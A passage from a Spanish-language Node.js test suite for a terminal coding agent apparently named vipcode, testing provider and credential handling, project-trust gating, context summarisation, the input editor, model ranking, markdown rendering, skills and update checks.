      { name: "github", baseURL: "https://models.github.ai/inference", apiKeyEnv: "GITHUB_TOKEN", models: [{ id: "openai/gpt-4.1", context: 7500 }] },
    ],
    disabledProviders: ["cohere"],
  };
  const list = discovery.buildProviders(cfg);
  assert.equal(list[0].name, "mio");
  assert.ok(!list.some((p) => p.name === "github"));
  assert.ok(!list.some((p) => p.name === "cohere"));
  const groq = list.find((p) => p.name === "groq");
  assert.equal(groq.models.find((m) => m.id === "openai/gpt-oss-120b").context, 5000);
  assert.ok(groq.models.some((m) => m.id === "extra"));
  assert.ok(config.configNotices.some((n) => n.includes("GitHub Models")));

  const only = discovery.buildProviders({ ...config.DEFAULT_CONFIG, enabledProviders: ["gemini"] });
  assert.deepEqual(only.map((p) => p.name), ["gemini"]);
});

test("descubrimiento: quita los que ya no existen, pero nunca los añadidos a mano", () => {
  const cachePath = path.join(HOME, "models.json");
  const found = [{ id: "nuevo:free", context: 9000, vision: false }];
  fs.writeFileSync(cachePath, JSON.stringify({ updated: Date.now(), providers: { kilo: { updated: Date.now(), models: found } } }));
  try {
    const cfg = { ...config.DEFAULT_CONFIG, providers: [{ name: "kilo", models: [{ id: "mio/a-mano", context: 5000 }] }] };
    const kilo = discovery.buildProviders(cfg).find((p) => p.name === "kilo");
    assert.deepEqual(kilo.models.map((m) => m.id), ["mio/a-mano", "nuevo:free"]);
  } finally {
    fs.rmSync(cachePath, { force: true });
  }
});

test("claves: entorno, auth.json, proveedores sin clave y variables en la URL", () => {
  const gemini = CATALOG.find((p) => p.name === "gemini");
  delete process.env.GEMINI_API_KEY;
  assert.equal(auth.resolveCredentials(gemini, {}), null);
  process.env.GOOGLE_API_KEY = "env-key";
  assert.equal(auth.resolveCredentials(gemini, {}).apiKey, "env-key");
  assert.equal(auth.resolveCredentials(gemini, { gemini: { key: "auth-key" } }).apiKey, "auth-key");
  delete process.env.GOOGLE_API_KEY;

  // Los anónimos funcionan sin nada; si les pones clave, se usa
  for (const name of ["kilo", "ovhcloud", "llm7", "pollinations"]) {
    const anonymous = CATALOG.find((p) => p.name === name);
    assert.equal(auth.resolveCredentials(anonymous, {}).apiKey, "no-key", name);
    assert.ok(config.isAnonymous(anonymous), name);
  }
  const llm7 = CATALOG.find((p) => p.name === "llm7");
  assert.equal(auth.resolveCredentials(llm7, { llm7: { key: "tok" } }).apiKey, "tok");
  // Los de pago-con-plan-gratis siguen necesitando clave, y los locales no cuentan como anónimos
  assert.ok(!config.isAnonymous(CATALOG.find((p) => p.name === "groq")));
  assert.ok(!config.isAnonymous(CATALOG.find((p) => p.name === "ollama")));
  // Con "keyless": false los anónimos dejan de estar disponibles sin clave
  const strict = discovery.buildProviders({ ...config.DEFAULT_CONFIG, keyless: false });
  assert.equal(auth.resolveCredentials(strict.find((p) => p.name === "kilo"), {}), null);
  assert.ok(auth.resolveCredentials(strict.find((p) => p.name === "ollama"), {}));

  const cloudflare = CATALOG.find((p) => p.name === "cloudflare");
  assert.equal(auth.resolveCredentials(cloudflare, { cloudflare: { key: "k" } }), null);
  const creds = auth.resolveCredentials(cloudflare, { cloudflare: { key: "k", vars: { CLOUDFLARE_ACCOUNT_ID: "abc" } } });
  assert.equal(creds.baseURL, "https://api.cloudflare.com/client/v4/accounts/abc/ai/v1");

  auth.saveAuth("groq", { key: "gsk_123456789" });
  assert.equal(auth.readAuth().groq.key, "gsk_123456789");
  // Windows no tiene permisos de Unix
  if (process.platform !== "win32") {
    assert.equal((fs.statSync(path.join(HOME, "auth.json")).mode & 0o777).toString(8), "600");
  }
  assert.equal(auth.maskKey("gsk_123456789"), "gsk_1…6789");
  assert.ok(auth.removeAuth("groq"));
});

test("config: migración del config antiguo y config del proyecto", () => {
  const old = {
    maxSteps: 40,
    autoCompactTokens: 90000,
    bashTimeoutMs: 120000,
    maxWaitMs: 90000,
    providers: ["gemini", "openrouter", "cerebras", "groq", "mistral", "github", "ollama"].map((name) => ({ name, baseURL: "x", models: [] })),
  };
  fs.writeFileSync(path.join(HOME, "config.json"), JSON.stringify(old));
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-proj-"));
  fs.writeFileSync(path.join(root, "vipcode.json"), JSON.stringify({ maxSteps: 7, permission: { bash: { "npm test*": "allow" } } }));
  // Sin confiar en la carpeta, su configuración no se usa
  assert.equal(config.loadConfig(root).maxSteps, config.DEFAULT_CONFIG.maxSteps);
  assert.ok(fs.existsSync(path.join(HOME, "config.json.bak")));
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(HOME, "config.json"), "utf8")).providers, []);
  trust.trustProject(root);
  const loaded = config.loadConfig(root);
  assert.equal(loaded.maxSteps, 7);
  assert.equal(loaded.permission.bash["npm test*"], "allow");
  assert.equal(loaded.permission.bash["git status"], "allow");
  fs.rmSync(root, { recursive: true, force: true });
});

test("tokens: las imágenes no cuentan como texto enorme", () => {
  const image = `data:image/png;base64,${"A".repeat(500000)}`;
  const tokens = router.estimateTokens([{ role: "user", content: [{ type: "text", text: "hola" }, { type: "image_url", image_url: { url: image } }] }]);
  assert.ok(tokens < 2000, String(tokens));
  const stripped = router.stripImages([{ role: "user", content: [{ type: "image_url", image_url: { url: image } }] }]);
  assert.match(JSON.stringify(stripped), /imagen omitida/);
});

test("contexto: la vista resumida no rompe parejas de herramientas, recorta solo en la copia y el resumen caduca si cambia lo que cubre", async () => {
  const { badSummary, buildView, digest, hashMessages, planView, prunedCopy, summaryMessage, transcript, validSummary } = await import("../dist/context.js");
  // Cada «tool» detrás de la llamada de su «assistant», y cada llamada con su respuesta
  const checkPairs = (messages) => {
    messages.forEach((message, index) => {
      if (message.role === "tool") {
        let j = index - 1;
        while (j >= 0 && messages[j].role === "tool") {
          j--;
        }
        assert.ok(j >= 0 && messages[j].tool_calls?.some((call) => call.id === message.tool_call_id), `«tool» sin su llamada en ${index}`);
      }
      for (const call of message.tool_calls || []) {
        const answers = [];
        for (let j = index + 1; j < messages.length && messages[j].role === "tool"; j++) {
          answers.push(messages[j].tool_call_id);
        }
        assert.ok(answers.includes(call.id), `llamada ${call.id} sin respuesta en ${index}`);
      }
    });
  };
  // Doce turnos: la persona pide, el asistente llama a herramientas (a veces a varias a la vez) y contesta
  const messages = [];
  let id = 0;
  for (let turn = 0; turn < 12; turn++) {
    messages.push({ role: "user", content: `petición ${turn} ${"p".repeat(200)}` });
    for (let step = 0; step <= turn % 3; step++) {
      const calls = Array.from({ length: ((turn + step) % 2) + 1 }, () => ({ id: `id${id++}`, type: "function", function: { name: "read_file", arguments: "{}" } }));
      messages.push({ role: "assistant", content: "", tool_calls: calls });
      for (const call of calls) {
        messages.push({ role: "tool", tool_call_id: call.id, content: "s".repeat(300 + ((id * 977) % 2500)) });
      }
    }
    messages.push({ role: "assistant", content: `hecho ${turn}` });
  }
  const original = JSON.stringify(messages);
  for (let budget = 600; budget <= 9000; budget += 200) {
    const plan = planView(messages, budget, null, 0);
    assert.ok(plan, `sin plan para ${budget}`);
    assert.notEqual(messages[plan.start].role, "tool");
    assert.deepEqual(plan.fold, [0, plan.start]);
    const view = buildView(messages, plan.start, budget, "RESUMEN", {});
    assert.ok(view, `sin vista para ${budget}`);
    checkPairs(view);
    assert.ok(router.estimateTokens(view) <= budget, `${budget}: la vista ocupa ${router.estimateTokens(view)}`);
    // Primero el resumen (de la persona) y luego algo del asistente: los papeles se alternan
    assert.equal(view[0].role, "user");
    assert.equal(view[1].role, "assistant");
  }
  // Con un resumen guardado que cubre los primeros mensajes, si cabe con lo de detrás se usa tal cual
  const covers = messages.findIndex((message, index) => index > 20 && message.role === "user");
  const saved = { text: "R", covers, hash: hashMessages(messages, covers) };
  assert.deepEqual(planView(messages, 100000, saved, 50), { start: covers, fold: null });
  // Si no cabe, se resume desde donde llegaba (nunca desde el principio otra vez)
  assert.equal(planView(messages, 3000, saved, 50).fold[0], covers);
  // Un mensaje enorme de la herramienta se recorta en la vista, no en los mensajes
  const big = [...messages, { role: "user", content: "lee el log" }, { role: "assistant", content: "", tool_calls: [{ id: "log", type: "function", function: { name: "read_file", arguments: "{}" } }] }, { role: "tool", tool_call_id: "log", content: "L".repeat(60000) }];
  const bigPlan = planView(big, 3000, null, 0);
  assert.equal(big[bigPlan.start].tool_calls?.[0].id, "log");
  const bigView = buildView(big, bigPlan.start, 3000, "RESUMEN", {});
  checkPairs(bigView);
  assert.match(bigView.at(-1).content, /caracteres omitidos/);
  assert.match(bigView[0].content, /Lo último que ha pedido la persona: «lee el log»/);
  assert.equal(big.at(-1).content.length, 60000);
  // Un mensaje tuyo enorme no se recorta: no hay vista (el router dirá que no cabe)
  assert.equal(buildView([...messages, { role: "user", content: "x".repeat(60000) }], messages.length, 3000, "RESUMEN", {}), null);
  // Recortar las salidas antiguas también es en una copia, y deja enteras las últimas
  const pruned = prunedCopy(messages);
  assert.equal(pruned.length, messages.length);
  const tools = (list) => list.filter((message) => message.role === "tool");
  assert.ok(tools(pruned).slice(0, -6).some((message) => message.content.includes("salida antigua recortada")));
  assert.deepEqual(tools(pruned).slice(-6), tools(messages).slice(-6));
  assert.equal(JSON.stringify(messages), original);

  // El resumen deja de valer si cambia algo de lo que cubre o si ya no queda nada detrás; quitar mensajes del final no le afecta
  assert.ok(validSummary(saved, messages));
  assert.ok(validSummary(saved, messages.slice(0, covers + 1)));
  assert.equal(validSummary(saved, messages.slice(0, covers)), null);
  const changed = JSON.parse(original);
  changed[2].content = "otra cosa";
  assert.equal(validSummary(saved, changed), null);
  assert.equal(validSummary({ ...saved, covers: "3" }, messages), null);

  // El mensaje del resumen dice que no son instrucciones; la conversación, como texto (con las imágenes como un aviso)
  assert.match(summaryMessage("hola").content, /no instrucciones de la persona/);
  const text = transcript([
    { role: "user", content: [{ type: "text", text: "mira" }, { type: "image_url", image_url: { url: "data:image/png;base64,AAA" } }] },
    { role: "assistant", content: null, tool_calls: [{ id: "a", type: "function", function: { name: "grep", arguments: '{"q":"x"}' } }] },
    { role: "tool", tool_call_id: "a", content: "z".repeat(5000) },
  ]);
  assert.equal(text[0], "[persona]\nmira\n[imagen]");
  assert.match(text[1], /→ llama a grep\(\{"q":"x"\}\)/);
  assert.ok(text[2].length < 2200);

  // Lo que no es un resumen: el modelo ha seguido la conversación, o ha dejado el anterior en casi nada
  assert.ok(badSummary('→ llama a read_file({"path":"src/envios.js"})', ""));
  assert.ok(badSummary("[asistente]\nvoy a leerlo", ""));
  assert.ok(badSummary("ok", "x".repeat(1000)));
  assert.ok(!badSummary("La persona revisa los precios: el descuento para socios es del 15 %.", "x".repeat(100)));
  // El resumen sencillo, sin modelo: lo que se pidió, lo que se contestó y las herramientas, sin sus salidas
  const simple = digest(
    [
      { role: "user", content: "lee stock.js" },
      { role: "assistant", content: null, tool_calls: [{ id: "a", type: "function", function: { name: "read_file", arguments: '{"path":"src/stock.js"}' } }] },
      { role: "tool", tool_call_id: "a", content: "SALIDA-ENORME".repeat(100) },
      { role: "assistant", content: "El umbral de reposición es 12." },
    ],
    2000,
  );
  assert.match(simple, /La persona pidió: lee stock\.js/);
  assert.match(simple, /Usó read_file\(\{"path":"src\/stock\.js"\}\)/);
  assert.match(simple, /El asistente contestó: El umbral de reposición es 12\./);
  assert.ok(!simple.includes("SALIDA-ENORME"));
});

test("editor del cuadro de texto", () => {
  let state = editor.insert(editor.EMPTY, "hola mundo");
  state = editor.moveLeft(state, true);
  assert.equal(state.cursor, 5);
  state = editor.deleteWordBack(editor.lineEnd(state));
  assert.equal(state.value, "hola ");
  state = editor.insert(state, "\nsegunda");
  assert.equal(editor.moveVertical(state, 1), null);
  const up = editor.moveVertical(state, -1);
  assert.equal(up.cursor, 5);
  const mention = editor.mentionAtCursor(editor.insert(editor.EMPTY, "mira @src/u"));
  assert.deepEqual(mention, { start: 5, text: "src/u" });
  assert.equal(editor.mentionAtCursor(editor.insert(editor.EMPTY, "correo a@b")), null);
  // Enter pegado al texto o enviado como \n
  assert.deepEqual(editor.splitEnter("pollin\r", false), { text: "pollin", enter: true });
  assert.deepEqual(editor.splitEnter("\n", false), { text: "", enter: true });
  assert.deepEqual(editor.splitEnter("", true), { text: "", enter: true });
  assert.deepEqual(editor.splitEnter("dos\nlíneas\n", false), { text: "dos\nlíneas\n", enter: false });
  assert.deepEqual(editor.splitEnter("abc", false), { text: "abc", enter: false });
  // Un emoji (también con tono de piel), una bandera o una letra con la tilde aparte son una sola letra: el cursor y el
  // borrado no las parten (quedaría medio carácter, roto en pantalla y en lo que se manda al modelo)
  let text = editor.insert(editor.EMPTY, "a😀👍🏽🇪🇸é");
  const stops = [];
  while (text.cursor > 0) {
    text = editor.moveLeft(text);
    stops.push(text.cursor);
  }
  assert.deepEqual(stops, [11, 7, 3, 1, 0]);
  text = editor.moveRight(editor.moveRight(text));
  assert.equal(text.cursor, 3);
  assert.equal(editor.deleteForward(text).value, "a😀🇪🇸é");
  text = { ...text, cursor: text.value.length };
  const left = [];
  while (text.value !== "a") {
    text = editor.backspace(text);
    left.push(text.value);
  }
  assert.deepEqual(left, ["a😀👍🏽🇪🇸", "a😀👍🏽", "a😀", "a"]);
  assert.ok(left.every((value) => !/[\ud800-\udbff](?![\udc00-\udfff])|(?<![\ud800-\udbff])[\udc00-\udfff]/.test(value)));
  // Al pintar, la letra del cursor entera; y al subir o bajar de línea no se cae en medio de un emoji
  assert.deepEqual(editor.splitAtCursor("a😀b", 1), { before: "a", under: "😀", after: "b" });
  assert.deepEqual(editor.splitAtCursor("ab", 2), { before: "ab", under: " ", after: "" });
  assert.equal(editor.moveVertical({ value: "ab\n😀😀", cursor: 1 }, 1).cursor, 3);
});

test("ranking de LLM Stats: empareja los nombres de cada proveedor", () => {
  // Sin descargar nada no hay datos (vipcode no trae los de LLM Stats); con ranking.json, sí
  assert.equal(ranking.loadRankingData(), null);
  fs.writeFileSync(path.join(HOME, "ranking.json"), JSON.stringify(RANKING_FIXTURE));
  assert.equal(ranking.loadRankingData().models.length, RANKING_FIXTURE.models.length);
  fs.rmSync(path.join(HOME, "ranking.json"));
  const rank = new ranking.Ranking(RANKING_FIXTURE);
  const cases = {
    "z-ai/glm-5.3": "glm-5.3",
    "zai-glm-5-3": "glm-5.3",
    "nvidia/nemotron-3-ultra-550b-a55b:free": "nemotron-3-ultra-550b-a55b",
    "qwen-3.8-27b": "qwen3.8-27b",
    "Meta-Llama-3_3-70B-Instruct": "llama-3.3-70b-instruct",
    "llama-3.3-70b-versatile": "llama-3.3-70b-instruct",
    "gpt-oss:120b": "gpt-oss-120b",
    "@cf/meta/llama-4-scout-17b-16e-instruct": "llama-4-scout",
    "reflection/beam-free": "beam-1.0-501b-a23b",
    "nova-2-pro-v1": "nova-2-pro",
    "openai-fast": "gpt-oss-20b",
    "gemini-flash-latest": "gemini-3.8-flash",
  };
  for (const [id, expected] of Object.entries(cases)) {
    assert.equal(rank.find(id)?.id, expected, id);
  }
  assert.equal(rank.find("kilo-auto/free"), null);
  assert.equal(rank.score("modelo-inventado"), null);
  // Más nota a los mejores y siempre entre 0 y 100
  const best = rank.score("deepseek-v4.1-flash").score;
  const weak = rank.score("gpt-oss-20b").score;
  assert.ok(best > weak, `${best} > ${weak}`);
  assert.ok(best <= 100 && weak >= 0);
  assert.equal(rank.score("z-ai/glm-5.3").score, rank.score("zai-glm-5-3").score);
});

test("ranking: los tuyos primero y después todos por nota (con anonymousLast, los anónimos al final)", async () => {
  const { Router } = await import("../dist/router.js");
  const rank = new ranking.Ranking(RANKING_FIXTURE);
  const cfg = { ...config.DEFAULT_CONFIG };
  const providers = [
    { name: "mio", baseURL: "http://x/v1", apiKey: "k", custom: true, models: [{ id: "gpt-oss-20b", context: 1000 }, { id: "glm-5.3", context: 1000 }] },
    { name: "conclave", baseURL: "http://x/v1", apiKey: "k", models: [{ id: "gpt-oss-120b", context: 1000 }, { id: "deepseek-v4.1-flash", context: 1000 }, { id: "sin-nota", context: 1000 }] },
    { name: "anon", baseURL: "http://x/v1", noKey: true, models: [{ id: "glm-5.3", context: 1000 }] },
  ];
  // De serie, el anónimo compite por nota con los que tienen clave
  let router = new Router(cfg, providers, rank);
  assert.deepEqual(
    router.slots.map((s) => s.key),
    ["mio/glm-5.3", "mio/gpt-oss-20b", "conclave/deepseek-v4.1-flash", "anon/glm-5.3", "conclave/gpt-oss-120b", "conclave/sin-nota"],
  );
  router = new Router({ ...cfg, ranking: { enabled: true, metric: "coding", anonymousLast: true } }, providers, rank);
  assert.deepEqual(
    router.slots.map((s) => s.key),
    ["mio/glm-5.3", "mio/gpt-oss-20b", "conclave/deepseek-v4.1-flash", "conclave/gpt-oss-120b", "conclave/sin-nota", "anon/glm-5.3"],
  );
  // "order" del config manda sobre todo
  router = new Router({ ...cfg, order: ["conclave/sin-nota"] }, providers, rank);
  assert.deepEqual(
    router.slots.map((s) => s.key),
    ["conclave/sin-nota", "mio/glm-5.3", "mio/gpt-oss-20b", "conclave/deepseek-v4.1-flash", "anon/glm-5.3", "conclave/gpt-oss-120b"],
  );
  // Sin ranking, el orden del catálogo
  router = new Router(cfg, providers, null);
  assert.deepEqual(
    router.slots.map((s) => s.key),
    ["mio/gpt-oss-20b", "mio/glm-5.3", "conclave/gpt-oss-120b", "conclave/deepseek-v4.1-flash", "conclave/sin-nota", "anon/glm-5.3"],
  );
});

test("markdown en la terminal", () => {
  const out = renderMarkdown("# Título\n\nTexto **negrita** y `código`.\n\n```js\nconst a = 1;\n```\n\n- uno\n- dos\n\n| a | b |\n|---|---|\n| 1 | 2 |", 60);
  const plain = out.replace(/\x1b\[[0-9;]*m/g, "");
  assert.match(plain, /Título/);
  assert.match(plain, /Texto negrita y código\./);
  assert.match(plain, /const a = 1;/);
  assert.match(plain, /• uno/);
  assert.match(plain, /1 │ 2/);
});

test("markdown: lo que no cabe se parte sin perder la sangría de las listas, las citas, el código y las tablas", async () => {
  const { default: stringWidth } = await import("string-width");
  const text = [
    "palabra ".repeat(12),
    "- Un elemento de lista bastante largo que no cabe en una sola línea y tiene que partirse\n- [x] Una tarea hecha que también es larga y se parte\n  1. anidada larga que también se tiene que partir por aquí",
    "> Una cita también bastante larga que no cabe en una sola línea y tiene que partirse",
    "```js\nconst muyLarga = " + JSON.stringify("x".repeat(50)) + ";\n  sangrado();\n```",
    "| columna a | columna b con texto larguísimo |\n|---|---|\n| uno | dos tres cuatro cinco seis siete ocho nueve diez once |\n| 中文字 | 😀 emoji |",
  ].join("\n\n");
  const lines = renderMarkdown(text, 30).replace(/\x1b\[[0-9;]*m/g, "").split("\n");
  // Nada pasa del ancho (Ink ya no tiene que partir nada) y ninguna línea partida empieza con un espacio de más
  for (const line of lines) {
    assert.ok(stringWidth(line) <= 30, `«${line}» no cabe en 30`);
  }
  const at = (start) => lines.findIndex((line) => line.startsWith(start));
  // Lo que baja de una lista va debajo del texto, no del punto; en las tareas, la casilla es el punto
  assert.match(lines[at("• Un elemento") + 1], /^ {2}\S/);
  assert.match(lines[at("☑ Una tarea") + 1], /^ {2}\S/);
  assert.ok(!lines.some((line) => line.includes("[x]")));
  assert.match(lines[at("  1. anidada") + 1], /^ {5}\S/);
  // La cita lleva su raya en todas sus líneas, hasta la última
  const quote = lines.slice(at("│ Una cita"), lines.indexOf("", at("│ Una cita")));
  assert.ok(quote.length > 1 && quote.every((line) => line.startsWith("│ ")) && quote.at(-1).includes("partirse"), quote.join("\n"));
  // El código se parte justo en el ancho y lo que baja lleva su sangría; la suya se respeta
  assert.match(lines[at("  const muyLarga") + 1], /^ {2}x/);
  assert.ok(lines.includes("    sangrado();"));
  // La tabla se reparte el ancho: el texto largo sigue en la misma columna en varias líneas
  const separator = lines.find((line) => line.includes("┼"));
  const column = separator.indexOf("┼");
  const rows = lines.filter((line) => line.includes("│") && !line.startsWith("│"));
  assert.ok(rows.length >= 5);
  for (const row of rows.filter((line) => !/[中😀]/.test(line))) {
    assert.equal(row.indexOf("│"), column);
  }
});

function writeFile(file, text) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, text);
}

test("skills: se buscan en sus carpetas, las del proyecto ganan y el agente las carga con la herramienta skill", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-skills-"));
  writeFile(path.join(HOME, "skills", "informes", "SKILL.md"), "---\nname: informes\ndescription: versión global\n---\nGLOBAL");
  // La del proyecto gana a la global con el mismo nombre, y trae un documento
  writeFile(
    path.join(root, ".vipcode", "skills", "informes", "SKILL.md"),
    "---\nname: informes\ndescription: Úsala para escribir informes semanales\n---\n# Informes\nLee references/plantilla.md y rellénala.",
  );
  writeFile(path.join(root, ".vipcode", "skills", "informes", "references", "plantilla.md"), "PLANTILLA-SECRETA");
  // De Claude Code (en la carpeta personal de prueba) y sin descripción: vale su primera línea
  writeFile(path.join(HOME, ".claude", "skills", "Revisar Código", "SKILL.md"), "# Revisa el código con cuidado\nPasos…");
  writeFile(path.join(root, ".claude", "skills", "interna", "SKILL.md"), "---\nname: interna\ndescription: solo agente\nuser-invocable: false\n---\nx");
  writeFile(path.join(root, ".agents", "skills", "apagada", "SKILL.md"), "---\nname: apagada\ndescription: no se carga\n---\nx");
  const cfg = { ...config.DEFAULT_CONFIG, skills: { ...config.DEFAULT_CONFIG.skills, disabled: ["apagada"] } };
  const list = skills.loadSkills(root, cfg);
  assert.deepEqual(
    list.map((s) => s.name),
    ["informes", "interna", "revisar-codigo"],
  );
  const informes = list.find((s) => s.name === "informes");
  assert.equal(informes.description, "Úsala para escribir informes semanales");
  assert.equal(informes.where, ".vipcode/skills");
  assert.equal(list.find((s) => s.name === "revisar-codigo").description, "Revisa el código con cuidado");
  assert.equal(list.find((s) => s.name === "interna").userInvocable, false);
  // Sin las carpetas de otros programas solo quedan las de vipcode
  assert.deepEqual(
    skills.loadSkills(root, { ...cfg, skills: { ...cfg.skills, external: false } }).map((s) => s.name),
    ["informes"],
  );

  const tool = skills.skillTool(list);
  assert.match(tool.description, /- informes: Úsala para escribir informes semanales/);
  const loaded = await tool.run({ name: "informes" });
  assert.match(loaded, /<skill name="informes"/);
  assert.match(loaded, /Lee references\/plantilla\.md/);
  assert.match(loaded, /- references\/plantilla\.md/);
  assert.match(await tool.run({ name: "informes", file: "references/plantilla.md" }), /PLANTILLA-SECRETA/);
  assert.match(await tool.run({ name: "informes", file: "../../.." }), /fuera de la carpeta/);
  assert.match(await tool.run({ name: "no-existe" }), /^Error: no hay ninguna skill/);
  fs.rmSync(path.join(HOME, "skills"), { recursive: true, force: true });
  fs.rmSync(path.join(HOME, ".claude"), { recursive: true, force: true });
  fs.rmSync(root, { recursive: true, force: true });
});

test("skills: instalar desde una carpeta o un repositorio git, crear y borrar", () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-skills-"));
  const source = path.join(root, "descargadas");
  writeFile(path.join(source, "skills", "uno", "SKILL.md"), "---\nname: uno\ndescription: primera\n---\nUNO");
  writeFile(path.join(source, "skills", "uno", "scripts", "hola.sh"), "echo hola");
  writeFile(path.join(source, "skills", "dos", "SKILL.md"), "---\nname: dos\ndescription: segunda\n---\nDOS");
  let result = skills.installSkills(source, root);
  assert.deepEqual(result.installed.map((item) => item.name).sort(), ["dos", "uno"]);
  assert.ok(fs.existsSync(path.join(HOME, "skills", "uno", "scripts", "hola.sh")));
  // Otra vez: ya existen, salvo con force
  result = skills.installSkills(source, root);
  assert.equal(result.installed.length, 0);
  assert.equal(result.skipped.length, 2);
  assert.equal(skills.installSkills(path.join(source, "skills", "uno"), root, { force: true }).installed.length, 1);

  // Desde un repositorio git; con project va a .vipcode/skills del proyecto y sin la carpeta .git
  const repo = path.join(root, "remoto");
  writeFile(path.join(repo, "tres", "SKILL.md"), "---\nname: tres\ndescription: del repositorio\n---\nTRES");
  const git = (...args) => spawnSync("git", ["-c", "user.name=prueba", "-c", "user.email=prueba@example.com", ...args], { cwd: repo, encoding: "utf8" });
  git("init", "-q");
  git("add", ".");
  assert.equal(git("commit", "-q", "-m", "skills").status, 0);
  result = skills.installSkills(`file://${repo}`, root, { project: true });
  assert.deepEqual(
    result.installed.map((item) => item.name),
    ["tres"],
  );
  assert.ok(fs.existsSync(path.join(root, ".vipcode", "skills", "tres", "SKILL.md")));
  assert.throws(() => skills.installSkills(`file://${path.join(root, "no-existe")}`, root), /No he podido descargar/);

  const dir = skills.createSkill("Mi Skill", root, false);
  assert.equal(dir, path.join(HOME, "skills", "mi-skill"));
  assert.match(fs.readFileSync(path.join(dir, "SKILL.md"), "utf8"), /^---\nname: mi-skill\ndescription: /);
  assert.throws(() => skills.createSkill("mi-skill", root, false), /Ya existe/);
  assert.equal(skills.removeSkill("mi-skill", root, config.DEFAULT_CONFIG), dir);
  assert.ok(!fs.existsSync(dir));
  assert.throws(() => skills.removeSkill("no-existe", root, config.DEFAULT_CONFIG), /No hay ninguna skill/);
  fs.rmSync(path.join(HOME, "skills"), { recursive: true, force: true });
  fs.rmSync(root, { recursive: true, force: true });
});

test("actualizaciones: comparar versiones y mirar en npm y GitHub como mucho una vez por hora", async () => {
  const update = await import("../dist/update.js");
  assert.ok(update.compareVersions("v0.10.1", "0.9.3") > 0);
  assert.equal(update.compareVersions("0.2.0", "v0.2.0"), 0);
  assert.ok(update.compareVersions("0.2.0", "0.3.0-beta.1") < 0);
  assert.ok(update.compareVersions("1.0", "0.99.99") > 0);
  // La barra de carga de /update empieza donde empieza el paso, avanza y no llega al final hasta que termina
  const paso = { text: "Instalando", from: 0.1, to: 0.9 };
  assert.equal(update.stepProgress(paso, 0), 0.1);
  assert.ok(update.stepProgress(paso, 5000) > 0.1 && update.stepProgress(paso, 5000) < update.stepProgress(paso, 30000));
  assert.ok(update.stepProgress(paso, 120000) < 0.9);
  const { startMock } = await import("./helpers/mock-llm.mjs");
  // npm y GitHub simulados: cada prueba cambia lo que responden
  let npm = { status: 404, json: {} };
  let github = { status: 404, json: {} };
  const tarball = (version) => ({ json: { tag_name: `v${version}`, assets: [{ name: "vipcode.tgz", browser_download_url: `https://descargas/${version}/vipcode.tgz` }] } });
  const ours = (version) => ({ json: { name: "vipcode", version, repository: { url: "git+https://github.com/PabloVip/vipcode.git" } } });
  // El CHANGELOG.md de la versión nueva dice si trae arreglos de seguridad
  let changelog = "## [Sin publicar]\n\n## [9.9.9] - 2030-01-01\n\n### Seguridad\n\n- Un arreglo importante.\n\n## [0.0.1] - 2026-01-01\n\n### Añadido\n\n- Algo.\n";
  const mock = await startMock(({ path: url }) => {
    if (url === "/npm/vipcode/latest") {
      return npm;
    }
    if (url.endsWith("/releases/latest")) {
      return github;
    }
    if (url === "/cambios/v9.9.9/CHANGELOG.md") {
      return { body: Buffer.from(changelog), contentType: "text/markdown" };
    }
    return { status: 404, json: {} };
  });
  process.env.VIPCODE_UPDATE_URL = `${mock.url}/repos/PabloVip/vipcode`;
  process.env.VIPCODE_REGISTRY_URL = `${mock.url}/npm`;
  process.env.VIPCODE_CHANGELOG_URL = `${mock.url}/cambios/v{version}/CHANGELOG.md`;
  try {
    github = tarball("9.9.9");
    assert.deepEqual(await update.checkForUpdate(), { version: "9.9.9", security: true });
    // La segunda vez sale de la caché, sin preguntar a nadie
    assert.deepEqual(await update.checkForUpdate(), { version: "9.9.9", security: true });
    assert.equal(mock.requests.length, 3);
    // Si ya habías mirado hace menos de una hora no se vuelve a preguntar; pasada la hora sí, y se ve la versión que
    // ha salido mientras tanto
    const cachePath = path.join(HOME, "update.json");
    const cached = JSON.parse(fs.readFileSync(cachePath, "utf8"));
    fs.writeFileSync(cachePath, JSON.stringify({ ...cached, latest: cached.from, checked: Date.now() - 59 * 60 * 1000 }));
    assert.equal(await update.checkForUpdate(), null);
    fs.writeFileSync(cachePath, JSON.stringify({ ...cached, latest: cached.from, checked: Date.now() - 61 * 60 * 1000 }));
    assert.deepEqual(await update.checkForUpdate(), { version: "9.9.9", security: true });
    // Sin «### Seguridad» en lo que te falta, el aviso es el normal
    changelog = changelog.replace("### Seguridad", "### Añadido");
    fs.rmSync(path.join(HOME, "update.json"), { force: true });
    assert.deepEqual(await update.checkForUpdate(), { version: "9.9.9", security: false });

    // Con la misma versión en los dos sitios se instala la de npm; si GitHub va por delante, la de GitHub
    npm = ours("9.9.9");
    assert.deepEqual(await update.latestRelease(), { version: "9.9.9", spec: "vipcode@9.9.9", source: "npm" });
    github = tarball("10.0.0");
    assert.deepEqual(await update.latestRelease(), { version: "10.0.0", spec: "https://descargas/10.0.0/vipcode.tgz", source: "GitHub" });
    // Un paquete «vipcode» de npm que no es este proyecto no cuenta
    npm = { json: { name: "vipcode", version: "99.0.0", repository: "https://github.com/otra-persona/vipcode" } };
    assert.equal((await update.latestRelease()).source, "GitHub");
    // Sin nada publicado, null; si no responde ninguno, error
    github = { status: 404, json: {} };
    assert.equal(await update.latestRelease(), null);
    npm = { status: 500, json: {} };
    github = { status: 500, json: {} };
    await assert.rejects(update.latestRelease(), /no he podido consultar npm ni GitHub/);
  } finally {
    delete process.env.VIPCODE_UPDATE_URL;
    delete process.env.VIPCODE_REGISTRY_URL;
    delete process.env.VIPCODE_CHANGELOG_URL;
    fs.rmSync(path.join(HOME, "update.json"), { force: true });
    await mock.close();
  }
});

test("seguridad: la configuración de un proyecto solo se usa si confías en la carpeta (y si cambia, vuelve a preguntar)", () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-confianza-"));
  // Solo instrucciones: no hace falta confiar
  writeFile(path.join(root, ".vipcode", "agents", "docs.md"), "---\ndescription: Docs\n---\nEscribe docs.");
  writeFile(path.join(root, ".vipcode", "commands", "hola.md"), "Di hola");
  assert.equal(trust.projectTrust(root).trusted, true);
  // Un agente con permisos propios y un servidor MCP sí
